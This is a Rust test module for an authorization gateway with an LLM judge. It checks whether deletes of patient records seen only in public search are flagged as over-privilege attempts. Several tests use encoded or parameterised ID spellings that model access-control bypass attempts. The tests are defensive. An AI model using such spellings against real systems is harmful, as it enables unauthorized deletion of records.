            r#"{"name":"billing","hosts":["billing.test"],"origin":"http://o:2","session":{"cookie":"SID"},"entries":["/login"],"mode":"enforce"}"#,
        )
        .unwrap();
        assert!(
            judge
                .observe(&emr, &list_response("alice", 0))
                .shape
                .is_some()
        );
        // The same route of another site has not reported its structure yet.
        assert!(
            judge
                .observe(&billing, &list_response("alice", 1))
                .shape
                .is_some()
        );
        assert!(
            judge
                .observe(&billing, &list_response("alice", 2))
                .shape
                .is_none()
        );
    }

    #[test]
    fn a_json_body_that_does_not_parse_reports_no_structure() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        let broken = Observation {
            body: b"{bad",
            ..list_response("alice", 0)
        };
        let summary = judge.observe(&site, &broken);
        assert_eq!(summary.observed, Observed::Json);
        assert!(summary.shape.is_none());
        // The first well-formed response of the route is the first structure.
        assert!(
            judge
                .observe(&site, &list_response("alice", 1))
                .shape
                .is_some()
        );
    }

    #[tokio::test]
    async fn trace_values_name_their_position_and_the_position_they_were_seen_at() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 0));
        let verdict = judge
            .judge(&site, &get("/api/patients/7", None, Some("alice"), 1_000))
            .await;
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7")
            .expect("the id is recorded");
        assert_eq!(
            value.slot.as_deref(),
            Some("GET /api/patients/{id} path[2]")
        );
        assert!(value.verified);
        assert_eq!(
            value.sources[0].slot.as_deref(),
            Some("GET /api/patients items[].id")
        );
        assert_eq!(value.object, None);
    }

    /// A request of `method` to `path` from alice's session, with no body.
    fn call<'a>(method: &'a str, path: &'a str, now_ms: u64) -> RequestFacts<'a> {
        RequestFacts {
            method,
            ..get(path, None, Some("alice"), now_ms)
        }
    }

    /// A site whose search shows every patient to any logged-in session, and whose
    /// DELETE of a patient takes no such source. The note on a patient takes them.
    /// The session's own listing is tier self.
    fn tiers_site(search_reliability: &str) -> SiteSpec {
        tiers_site_in("enforce", search_reliability)
    }

    /// [`tiers_site`] in `mode`.
    fn tiers_site_in(mode: &str, search_reliability: &str) -> SiteSpec {
        site(&format!(
            r#","mode":"{mode}","objects":{{
                "classes":[{{"id":"patient","name":"患者"}}],
                "slots":[
                    {{"key":"GET /api/search results[].id","class":"patient","source":"admin","tier":"public","reliability":"{search_reliability}"}},
                    {{"key":"GET /api/patients patients[].id","class":"patient","source":"admin","tier":"self","reliability":"high"}},
                    {{"key":"DELETE /api/patients/{{id}} path[2]","class":"patient","source":"admin","accepts_public":false,"reliability":"high"}},
                    {{"key":"POST /api/patients/{{id}}/notes path[2]","class":"patient","source":"admin","accepts_public":true,"reliability":"high"}}
                ]}}"#
        ))
    }

    const SEARCH_BODY: &[u8] = br#"{"results":[{"id":"7005","name":"B"}]}"#;

    /// The state part of the prompt Jev was sent. The questions carry the
    /// instructions, which name every field, so a check that a field is absent
    /// looks past them.
    fn state_of(sent: &str) -> &str {
        &sent[sent.find(r#""state""#).expect("the prompt carries a state")..]
    }

    #[tokio::test]
    async fn a_public_search_shows_an_object_but_proves_no_delete_of_it() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        fake.answer("DENY", "BENIGN");
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(
            fake.calls(),
            1,
            "an attempt goes to Jev, never allowed on its own"
        );
        let sent = fake.sent.lock().unwrap()[0].clone();
        assert!(sent.contains(r#""attempt":"over_privilege""#), "{sent}");
        assert!(
            sent.contains(r#""public_access":{"accepts":false,"reliability":"high"}"#),
            "{sent}"
        );
        assert!(sent.contains("(tier public, reliability high)"), "{sent}");
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7005")
            .expect("the id is recorded");
        assert_eq!(
            value.attempt,
            Some(xshield_core::context::Attempt::OverPrivilege)
        );
        assert!(!value.verified);
        assert_eq!(value.sources[0].tier, Some(Tier::Public));
        assert_eq!(value.sources[0].reliability, Some(Reliability::High));
    }

    #[tokio::test]
    async fn a_slug_id_at_a_declared_id_is_judged_as_that_closed_position() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(
            &site,
            &shown_by(
                "/api/search",
                br#"{"results":[{"id":"PT-7004","name":"C"}]}"#,
            ),
        );
        fake.answer("DENY", "BENIGN");
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/PT-7004", 1_000))
            .await;
        // The public search showed the slug, and the declared closed id governs it: an attempt,
        // not a fast allow of an open read.
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 1);
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "PT-7004")
            .expect("the slug is recorded");
        assert_eq!(
            value.slot.as_deref(),
            Some("DELETE /api/patients/{id} path[2]")
        );
        assert_eq!(
            value.attempt,
            Some(xshield_core::context::Attempt::OverPrivilege)
        );
        assert!(!value.unplaced);
    }

    #[tokio::test]
    async fn a_parameter_on_a_declared_id_is_judged_as_that_closed_position() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(
            &site,
            &shown_by(
                "/api/search",
                br#"{"results":[{"id":"7005;jsessionid=a","name":"B"}]}"#,
            ),
        );
        fake.answer("DENY", "BENIGN");
        let verdict = judge
            .judge(
                &site,
                &call("DELETE", "/api/patients/7005;jsessionid=a", 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7005;jsessionid=a")
            .expect("the id is recorded");
        assert_eq!(
            value.slot.as_deref(),
            Some("DELETE /api/patients/{id} path[2]")
        );
        assert_eq!(
            value.attempt,
            Some(xshield_core::context::Attempt::OverPrivilege)
        );
    }

    #[tokio::test]
    async fn an_escaped_slash_in_a_declared_id_is_judged_as_that_closed_position() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(
            &site,
            &shown_by(
                "/api/search",
                br#"{"results":[{"id":"PT/7004","name":"C"}]}"#,
            ),
        );
        fake.answer("DENY", "BENIGN");
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/PT%2F7004", 1_000))
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "PT/7004")
            .expect("the id is recorded");
        assert_eq!(
            value.slot.as_deref(),
            Some("DELETE /api/patients/{id} path[2]")
        );
        assert_eq!(
            value.attempt,
            Some(xshield_core::context::Attempt::OverPrivilege)
        );
    }

    #[tokio::test]
    async fn a_path_that_cannot_be_templated_goes_to_jev_and_its_id_is_labelled_unplaced() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        // Longer than the canonical bound, so the path has no template the map can name. Its
        // other segments are route words, so the id it ends with is the only value, and the
        // public search showed it to this session.
        let filler = "/abcdefghijklmnopqrstuvwxyz".repeat(10);
        let path = format!("/api/patients{filler}/7005");
        let verdict = judge
            .judge(&site, &get(&path, None, Some("alice"), 1_000))
            .await;
        assert_ne!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1, "an unplaced request goes to Jev");
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7005")
            .expect("the id is recorded");
        assert!(value.unplaced);
        assert!(!value.verified);
        assert_eq!(value.attempt, None);
    }

    #[tokio::test]
    async fn an_attempt_is_not_served_from_the_allow_cache() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        // Jev allows the first DELETE; the second identical DELETE must still go to Jev.
        let first = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        let second = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 2_000))
            .await;
        assert_eq!(second.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn an_administrators_allow_is_not_reused_once_the_role_changes() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = admin_site();
        judge.observe(
            &site,
            &home_for("root", br#"{"doctor":{"id":"DR-A"},"role":"admin"}"#),
        );
        judge.observe(
            &site,
            &Observation {
                path: "/api/admin/patients",
                body: br#"{"patients":[{"id":"7005"}]}"#,
                ..list_response("root", 1_000)
            },
        );
        // The patient is proven by the administrator listing, but the query names a patient the
        // session has never seen, so Jev judges the request and allows it, and the allow is cached.
        let first = judge
            .judge(
                &site,
                &RequestFacts {
                    query: Some("ref=PT-7009"),
                    ..call_as("DELETE", "/api/patients/7005", "root", 2_000)
                },
            )
            .await;
        assert_eq!(first.record.decision_path, DecisionPath::JevAllow);
        // The home page now declares another role. The patient is no longer proven for this
        // session, so the same request goes to Jev again rather than reusing the admin's allow.
        judge.observe(
            &site,
            &home_for("root", br#"{"doctor":{"id":"DR-A"},"role":"staff"}"#),
        );
        let second = judge
            .judge(
                &site,
                &RequestFacts {
                    query: Some("ref=PT-7009"),
                    ..call_as("DELETE", "/api/patients/7005", "root", 3_000)
                },
            )
            .await;
        assert_eq!(second.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn equivalent_spellings_of_a_delete_are_the_same_attempt() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        fake.answer("DENY", "BENIGN");
        // A trailing slash, a doubled slash and an escaped digit name the same patient on the
        // same route, so each is an attempt at the same position and goes to Jev once.
        for (now_ms, path) in [
            (1_000, "/api/patients/7005/"),
            (2_000, "/api/patients//7005"),
            (3_000, "/api/patients/%37005"),
        ] {
            let verdict = judge.judge(&site, &call("DELETE", path, now_ms)).await;
            assert_eq!(
                verdict.record.decision_path,
                DecisionPath::JevDeny,
                "{path}"
            );
            let value = verdict
                .record
                .trace
                .values
                .iter()
                .find(|value| value.value == "7005")
                .expect("the id is recorded");
            assert_eq!(
                value.slot.as_deref(),
                Some("DELETE /api/patients/{id} path[2]"),
                "{path}"
            );
            assert_eq!(
                value.attempt,
                Some(xshield_core::context::Attempt::OverPrivilege),
                "{path}"
            );
        }
        assert_eq!(fake.calls(), 3, "each spelling goes to Jev once");
    }

    #[tokio::test]
    async fn an_attempt_echoed_by_its_own_response_teaches_the_session_nothing() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site_in("observe", "high");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        fake.answer("DENY", "BENIGN");
        // Observe mode forwards the attempt. Its answer echoes the id it deleted under a field
        // the map does not classify, which would prove the id if the session learned it.
        let attempt = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        assert!(attempt.forward, "observe mode forwards the request");
        assert_eq!(attempt.record.decision_path, DecisionPath::JevDeny);
        judge.observe(
            &site,
            &Observation {
                method: "DELETE",
                path: "/api/patients/7005",
                body: br#"{"deleted":"7005"}"#,
                sent: &attempt.sent,
                echo: &attempt.echo,
                ..list_response("alice", 1_001)
            },
        );
        let again = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 2_000))
            .await;
        assert_eq!(again.record.decision_path, DecisionPath::JevDeny);
        let value = again
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7005")
            .expect("the id is recorded");
        assert_eq!(
            value.attempt,
            Some(xshield_core::context::Attempt::OverPrivilege)
        );
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_later_listing_of_the_sessions_own_patient_ends_the_attempt() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        fake.answer("DENY", "BENIGN");
        let attempt = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        assert_eq!(attempt.record.decision_path, DecisionPath::JevDeny);
        // The session then lists its own patients, and 7005 is one of them: the listing is a
        // source of the value now, so the value is no longer only public.
        judge.observe(
            &site,
            &shown_by(
                "/api/patients",
                br#"{"patients":[{"id":"7005","name":"B"}]}"#,
            ),
        );
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 2_000))
            .await;
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7005")
            .expect("the id is recorded");
        assert_eq!(value.attempt, None, "the own listing is a source");
        // The own listing proves the value, as an untiered listing would, so the delete is a fast
        // allow and Jev is not called a second time.
        assert!(value.verified, "the own listing proves the value");
        assert!(verdict.forward, "a verified delete is forwarded");
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1, "the second delete does not reach Jev");
    }

    /// A site whose admin listing shows its patients only to administrator sessions, and whose
    /// DELETE of a patient takes no public source. The session's role is the `role` position.
    fn admin_site() -> SiteSpec {
        site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"doctor","name":"医生"},{"id":"staff","name":"员工"},{"id":"patient","name":"患者"}],
                "slots":[
                    {"key":"GET /api/home doctor.id","class":"doctor","source":"admin","identity":"user"},
                    {"key":"GET /api/home role","class":"staff","source":"admin","identity":"role"},
                    {"key":"GET /api/admin/patients patients[].id","class":"patient","source":"admin","tier":"admin","reliability":"high"},
                    {"key":"DELETE /api/patients/{id} path[2]","class":"patient","source":"admin","accepts_public":false,"reliability":"high"}
                ]}"#,
        )
    }

    /// A `method` request to `path` from `credential`'s session, with no body.
    fn call_as<'a>(
        method: &'a str,
        path: &'a str,
        credential: &'a str,
        now_ms: u64,
    ) -> RequestFacts<'a> {
        RequestFacts {
            method,
            ..get(path, None, Some(credential), now_ms)
        }
    }

    #[tokio::test]
    async fn an_administrator_who_found_a_patient_in_the_admin_listing_may_delete_it() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = admin_site();
        judge.observe(
            &site,
            &home_for("root", br#"{"doctor":{"id":"DR-A"},"role":"admin"}"#),
        );
        judge.observe(
            &site,
            &Observation {
                path: "/api/admin/patients",
                body: br#"{"patients":[{"id":"7005"}]}"#,
                ..list_response("root", 1_000)
            },
        );
        let verdict = judge
            .judge(
                &site,
                &call_as("DELETE", "/api/patients/7005", "root", 2_000),
            )
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7005")
            .expect("the id is recorded");
        assert!(value.verified);
        assert_eq!(value.attempt, None);
    }

    #[tokio::test]
    async fn an_administrator_who_never_saw_the_patient_is_still_blocked() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = admin_site();
        judge.observe(
            &site,
            &home_for("root", br#"{"doctor":{"id":"DR-A"},"role":"admin"}"#),
        );
        fake.answer("DENY", "BENIGN");
        let verdict = judge
            .judge(
                &site,
                &call_as("DELETE", "/api/patients/7005", "root", 2_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 1, "an object nobody showed goes to Jev");
        let sent = fake.sent.lock().unwrap()[0].clone();
        assert!(
            !state_of(&sent).contains(r#""attempt""#),
            "no sighting, so no attempt: {sent}"
        );
    }

    #[tokio::test]
    async fn an_admin_listing_proves_nothing_to_a_session_without_the_role() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = admin_site();
        confirm_identity(&judge, &site, "alice");
        judge.observe(
            &site,
            &Observation {
                path: "/api/admin/patients",
                body: br#"{"patients":[{"id":"7005"}]}"#,
                ..list_response("alice", 1_000)
            },
        );
        fake.answer("DENY", "BENIGN");
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 2_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 1);
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7005")
            .expect("the id is recorded");
        assert!(!value.verified);
        assert_eq!(value.attempt, None);
    }

    #[tokio::test]
    async fn a_public_sighting_still_proves_a_note_on_the_patient() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        let verdict = judge
            .judge(&site, &call("POST", "/api/patients/7005/notes", 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7005")
            .expect("the id is recorded");
        assert!(value.verified);
        assert!(value.attempt.is_none());
    }

    #[tokio::test]
    async fn a_weak_public_tier_proves_the_delete_as_it_did_before_tiers() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("low");
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    /// A site whose `GET /api/home` declares the user and the organisation of the session, whose
    /// organisation list is tier `org` and whose public search is tier `public`.
    fn org_site() -> SiteSpec {
        site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"patient","name":"患者"},{"id":"doctor","name":"医生"},{"id":"org","name":"机构"}],
                "slots":[
                    {"key":"GET /api/home doctor.id","class":"doctor","source":"admin","identity":"user"},
                    {"key":"GET /api/home org","class":"org","source":"admin","identity":"org"},
                    {"key":"GET /api/search results[].id","class":"patient","source":"admin","tier":"public","reliability":"high"},
                    {"key":"GET /api/org/patients patients[].id","class":"patient","source":"admin","tier":"org","reliability":"high"},
                    {"key":"DELETE /api/patients/{id} path[2]","class":"patient","source":"admin","accepts_public":false,"reliability":"high"}
                ]}"#,
        )
    }

    const ORG_LIST_BODY: &[u8] = br#"{"patients":[{"id":"7005","name":"B"}]}"#;

    /// `alice`'s session, in organisation `org`.
    fn home_in(judge: &Judge<FakeJev>, site: &SiteSpec, org: &str) {
        let body: &'static [u8] = if org == "o1" {
            br#"{"doctor":{"id":"DR-A"},"org":"o1"}"#
        } else {
            br#"{"doctor":{"id":"DR-A"},"org":"o2"}"#
        };
        judge.observe(site, &home_for("alice", body));
    }

    #[tokio::test]
    async fn an_organisation_list_proves_a_value_to_the_organisation_it_was_shown_in() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = org_site();
        home_in(&judge, &site, "o1");
        judge.observe(&site, &shown_by("/api/org/patients", ORG_LIST_BODY));
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a_session_that_changes_organisation_is_no_longer_proved_by_the_old_list() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = org_site();
        home_in(&judge, &site, "o1");
        judge.observe(&site, &shown_by("/api/org/patients", ORG_LIST_BODY));
        let before = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        assert_eq!(before.record.decision_path, DecisionPath::FastAllow);
        // The same user and credential, now in another organisation: no fresh session, but the list
        // shown under `o1` proves nothing in `o2`, so Jev decides, and it is not an attempt.
        let moved = judge.observe(
            &site,
            &home_for("alice", br#"{"doctor":{"id":"DR-A"},"org":"o2"}"#),
        );
        assert_eq!(moved.fresh, None);
        fake.answer("DENY", "BENIGN");
        let after = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 2_000))
            .await;
        assert!(!after.forward);
        assert_eq!(after.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 1);
        let sent = fake.sent.lock().unwrap()[0].clone();
        assert!(!state_of(&sent).contains(r#""attempt""#), "{sent}");
    }

    #[tokio::test]
    async fn a_list_fetched_again_in_the_new_organisation_proves_the_value_again() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = org_site();
        home_in(&judge, &site, "o1");
        judge.observe(&site, &shown_by("/api/org/patients", ORG_LIST_BODY));
        home_in(&judge, &site, "o2");
        judge.observe(&site, &shown_by("/api/org/patients", ORG_LIST_BODY));
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 2_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a_public_search_and_an_organisation_list_are_not_an_attempt() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = org_site();
        home_in(&judge, &site, "o1");
        judge.observe(&site, &shown_by("/api/search", ORG_LIST_BODY_SEARCH));
        judge.observe(&site, &shown_by("/api/org/patients", ORG_LIST_BODY));
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
    }

    const ORG_LIST_BODY_SEARCH: &[u8] = br#"{"results":[{"id":"7005","name":"B"}]}"#;

    #[test]
    fn the_allow_cache_key_names_the_organisation() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = org_site();
        let login = resolved(&site, "/api/patients/7", None);
        let request = get("/api/patients/7", None, Some("alice"), 1_000);
        let key = |org: Option<Digest16>| {
            judge.cache_key(&request, &login, &[], site.policy_digest(), false, org)
        };
        let o1 = Some(judge.key.mac("identity.org", b"o1"));
        let o2 = Some(judge.key.mac("identity.org", b"o2"));
        assert_ne!(key(o1), key(o2));
        assert_ne!(key(o1), key(None));
        assert_eq!(key(o1), key(o1));
    }

    #[tokio::test]
    async fn a_site_without_tiers_judges_the_same_search_then_delete_as_before() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/search", SEARCH_BODY));
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        // The search does not name the kind of the id, so the id is unverified and Jev decides.
        assert_eq!(fake.calls(), 1);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        let sent = fake.sent.lock().unwrap()[0].clone();
        let state = state_of(&sent);
        assert!(
            !state.contains(r#""attempt""#) && !state.contains(r#""public_access""#),
            "{sent}"
        );
        assert!(!state.contains("tier"), "{sent}");
        assert!(
            state.contains(r#""seen_as":["id @ GET /api/search"]"#),
            "{sent}"
        );
    }

    #[tokio::test]
    async fn a_value_no_response_showed_is_not_an_attempt() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = tiers_site("high");
        confirm(&judge, &site, "alice");
        fake.answer("DENY", "BENIGN");
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7006", 1_000))
            .await;
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert_eq!(fake.calls(), 1);
        let sent = fake.sent.lock().unwrap()[0].clone();
        assert!(!state_of(&sent).contains(r#""attempt""#), "{sent}");
        let value = verdict
            .record
            .trace
            .values
            .iter()
            .find(|value| value.value == "7006")
            .expect("the id is recorded");
        assert!(value.attempt.is_none());
    }

    #[tokio::test]
    async fn an_administrator_listing_is_no_public_sighting_and_no_attempt() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"patient","name":"患者"}],
                "slots":[
                    {"key":"GET /api/admin/search results[].id","class":"patient","source":"admin","tier":"admin","reliability":"high"},
                    {"key":"DELETE /api/patients/{id} path[2]","class":"patient","source":"admin","accepts_public":false,"reliability":"high"}
                ]}"#,
        );
        confirm(&judge, &site, "alice");
        judge.observe(&site, &shown_by("/api/admin/search", SEARCH_BODY));
        fake.answer("DENY", "BENIGN");
        let verdict = judge
            .judge(&site, &call("DELETE", "/api/patients/7005", 1_000))
            .await;
        assert_eq!(fake.calls(), 1);
        let sent = fake.sent.lock().unwrap()[0].clone();
        let state = state_of(&sent);
        assert!(state.contains("(tier admin, reliability high)"), "{sent}");
        assert!(!state.contains(r#""attempt""#), "{sent}");
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
    }

    #[tokio::test]
    async fn medium_tightens_delete_and_put_on_an_unidentified_site_but_not_gets_or_identified_sites()
     {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let unauth = site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"patient","name":"患者"}],
                "slots":[
                    {"key":"GET /api/search results[].id","class":"patient","source":"rule","tier":"public","reliability":"medium"},
                    {"key":"GET /api/patients patients[].id","class":"patient","source":"rule","tier":"self","reliability":"medium"},
                    {"key":"DELETE /api/patients/{id} path[2]","class":"patient","source":"rule","accepts_public":false,"reliability":"medium"},
                    {"key":"PUT /api/patients/{id} path[2]","class":"patient","source":"rule","accepts_public":false,"reliability":"medium"},
                    {"key":"GET /api/patients/{id} path[2]","class":"patient","source":"rule","accepts_public":false,"reliability":"medium"}
                ]}"#,
        );
        confirm(&judge, &unauth, "alice");
        judge.observe(&unauth, &shown_by("/api/search", SEARCH_BODY));
        judge.observe(
            &unauth,
            &shown_by(
                "/api/patients",
                br#"{"patients":[{"id":"7001","name":"A"}]}"#,
            ),
        );

        // DELETE and PUT of a patient only seen in the public search go to Jev as attempts.
        for method in ["DELETE", "PUT"] {
            fake.answer("DENY", "BENIGN");
            let verdict = judge
                .judge(&unauth, &call(method, "/api/patients/7005", 1_000))
                .await;
            assert!(!verdict.forward, "{method}");
            assert_eq!(
                verdict.record.decision_path,
                DecisionPath::JevDeny,
                "{method}"
            );
            let value = verdict
                .record
                .trace
                .values
                .iter()
                .find(|value| value.value == "7005")
                .expect("the id is recorded");
            assert_eq!(
                value.attempt,
                Some(xshield_core::context::Attempt::OverPrivilege),
                "{method}"
            );
        }
        assert_eq!(fake.calls(), 2);

        // An own patient from the self listing still fast-allows DELETE and PUT, and an ordinary
        // GET of the searched patient still fast-allows at medium reliability.
        for (method, path) in [
            ("DELETE", "/api/patients/7001"),
            ("PUT", "/api/patients/7001"),
            ("GET", "/api/patients/7005"),
        ] {
            let verdict = judge.judge(&unauth, &call(method, path, 2_000)).await;
            assert!(verdict.forward, "{method} {path}");
            assert_eq!(
                verdict.record.decision_path,
                DecisionPath::FastAllow,
                "{method} {path}"
            );
        }
        assert_eq!(fake.calls(), 2);

        // On a site that declares user identity, medium reliability stays non-tightening.
        let identified = site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"doctor","name":"医生"},{"id":"patient","name":"患者"}],
                "slots":[
                    {"key":"GET /api/home doctor.id","class":"doctor","source":"admin","identity":"user"},
                    {"key":"GET /api/search results[].id","class":"patient","source":"rule","tier":"public","reliability":"medium"},
                    {"key":"DELETE /api/patients/{id} path[2]","class":"patient","source":"rule","accepts_public":false,"reliability":"medium"}
                ]}"#,
        );
        confirm_identity(&judge, &identified, "alice");
        judge.observe(&identified, &shown_by("/api/search", SEARCH_BODY));
        let allowed = judge
            .judge(&identified, &call("DELETE", "/api/patients/7005", 3_000))
            .await;
        assert!(allowed.forward);
        assert_eq!(allowed.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 2);
    }

    /// A site whose `GET /api/home` declares the doctor id as the session's user and its `role` as
    /// the session's role (docs/07 section 7.9.15).
    fn identity_site() -> SiteSpec {
        site(
            r#","mode":"enforce","objects":{
                "classes":[{"id":"doctor","name":"医生"},{"id":"staff","name":"员工"}],
                "slots":[
                    {"key":"GET /api/home doctor.id","class":"doctor","source":"admin","identity":"user"},
                    {"key":"GET /api/home role","class":"staff","source":"admin","identity":"role"}
                ]}"#,
        )
    }

    /// A successful `GET /api/home` answered to `credential` with `body`.
    fn home_for<'a>(credential: &'a str, body: &'a [u8]) -> Observation<'a> {
        Observation {
            path: "/api/home",
            body,
            ..list_response(credential, 0)
        }
    }

    /// The identity a decision record carries, when it carries one.
    fn identity_of(record: &DecisionRecord) -> Option<xshield_core::context::TraceIdentity> {
        record
            .trace
            .session
            .as_ref()
            .and_then(|session| session.identity.clone())
    }

    #[tokio::test]
    async fn a_declared_identity_tags_the_decisions_of_its_session() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = identity_site();
        let before = judge
            .judge(&site, &get("/api/patients", None, Some("alice"), 0))
            .await;
        assert_eq!(identity_of(&before.record), None, "nothing shown yet");
        judge.observe(
            &site,
            &home_for("alice", br#"{"doctor":{"id":"DR-A"},"role":"Admin"}"#),
        );
        let alice = judge
            .judge(&site, &get("/api/patients", None, Some("alice"), 1))
            .await;
        let tag = identity_of(&alice.record).expect("the response declared the identity");
        assert_eq!(tag.org, None);
        assert_eq!(tag.role.as_deref(), Some("admin"));
